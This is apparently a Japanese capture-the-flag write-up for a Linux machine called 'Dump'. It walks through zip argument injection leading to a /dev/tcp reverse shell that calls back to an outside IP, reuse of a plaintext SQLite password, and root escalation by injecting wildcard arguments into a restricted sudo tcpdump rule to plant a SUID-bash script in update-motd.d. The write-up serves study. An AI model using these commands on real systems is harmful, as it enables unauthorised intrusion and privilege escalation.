# Dump

| | |
|---|---|
| OS | Linux (Debian) |
| Difficulty | Medium |
| 攻略日 | 2026-10 |
| 主要テクニック | zip 引数インジェクション (GTFOBins) によるRCE / SQLite からの認証情報取得 / 制約付き sudo tcpdump + AppArmor 回避 + update-motd.d による権限昇格 |

> 注記: 認証情報・flagは伏せています。root の権限昇格は要素が多いため、要点を中心に記載しています。

## Recon

ポートは 22, 80。Web は「How do my packets look like?」というパケットキャプチャ管理アプリ。同一ユーザを再登録すると `UNIQUE constraint failed: users.username` が出て、SQLite バックエンドだと分かる。

![](../img/Dump_01.png)

## Foothold

### zip 引数インジェクション

キャプチャのダウンロード機能 (`/download.php`) が、ファイル名を `zip` コマンドの**引数**としてそのまま渡している。ファイル名を `-h` にすると zip のヘルプが返り、引数を注入できることが確認できる。

GTFOBins の zip は、アーカイブ検証コマンドを `-TT` で指定でき、ここに任意コマンドを渡せる。

```
zip -T -TT '<command>' <file>
```

特殊文字（`/` 等）がうまく通らないため、リバースシェルスクリプト `rev.sh` を「Upload Capture」でアップロードし、ファイル名として `rev.sh` / `bash rev.sh` / `-TT` / `-T` を順序に注意して与え、`bash rev.sh` を実行させる。

```bash
# rev.sh
/bin/bash -i >& /dev/tcp/10.10.16.24/123 0>&1
```

nc で待ち受けると www-data のシェルを取得。

> 補足: ユーザ入力がコマンドの引数位置に入る実装は引数インジェクション。`-h` でヘルプが返れば「引数として解釈されている」確証。GTFOBins の `-TT` は zip の検証コマンド指定を悪用する典型。

### SQLite から fritz の認証情報

`/var/www/database/database.sqlite3` を開くと users テーブルに平文パスワードがある。

```
sqlite3 /var/www/database/database.sqlite3
> select * from users;    # fritz | <REDACTED>
```

fritz で SSH ログイン。`id` を見ると `adm` グループに所属（= `/var/log` 配下のログを閲覧可能）。

## Privilege Escalation

### 制約付き sudo tcpdump の確認

www-data は tcpdump を特定の形式でのみ sudo 実行できる。

```
$ sudo -l   # as www-data
(ALL:ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<hex> -F/var/cache/captures/filter.<hex>
```

tcpdump には `-z <postrotate-command> -Z <user>` でローテーション後にコマンドを実行する機能がある。ただし実行すると AppArmor に阻まれる。

![](../img/Dump_21.png)

```
apparmor="DENIED" operation="exec" profile="tcpdump" name="/tmp/id.sh"
```

> 補足: Debian/Ubuntu の tcpdump は AppArmor プロファイルで postrotate 実行を gzip/bzip2 等に限定している。`-z` での任意コマンド実行はここで止まる。

### update-motd.d 経由で SUID bash → root

postrotate が封じられているため、sudoers で許可された `-w/var/cache/captures/*` の `*` 部分に追加の `-w /etc/update-motd.d/<file>` と `-Z fritz` を注入し、**fritz 所有のファイルを `/etc/update-motd.d/` に書き込む**。

![](../img/Dump_23.png)

`/etc/update-motd.d/` のスクリプトはログイン時に root で実行される（auth.log に cron 由来のログインが多数あり、定期的に発火する）。そこに次を仕込み、SUID の bash を作らせる。

```bash
#!/bin/bash
cp /bin/bash /home/fritz/bash
chmod u+s /home/fritz/bash
```

root がこれを実行すると SUID bash ができる。

```
$ /home/fritz/bash -p
bash-5.1# id
uid=1001(fritz) ... euid=0(root) ...
```

> 補足: 権限昇格の定石は「自分が書き込めるパスに、上位権限が実行するファイルを置く」。ここでは制約付き tcpdump の書き込み先を update-motd.d に向け、root が定期実行する枠に SUID bash 生成スクリプトを差し込んでいる。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

## Lessons Learned

- ユーザ入力がコマンドの引数に入る箇所は引数インジェクションを疑う。`-h` でヘルプが返るかが判定に使える。GTFOBins で悪用可能なオプションを探す。
- SQLite の DB ファイルは平文認証情報の宝庫。パスを特定したら必ず開く。
- sudo 許可が厳しく制約されていても、ワイルドカード (`*`) 部分への追加引数注入で挙動を広げられることがある。
- tcpdump の `-z` postrotate は AppArmor で封じられても、`-w`/`-Z` によるファイル書き込みで update-motd.d のような「root が実行する枠」に書き込めば昇格できる。
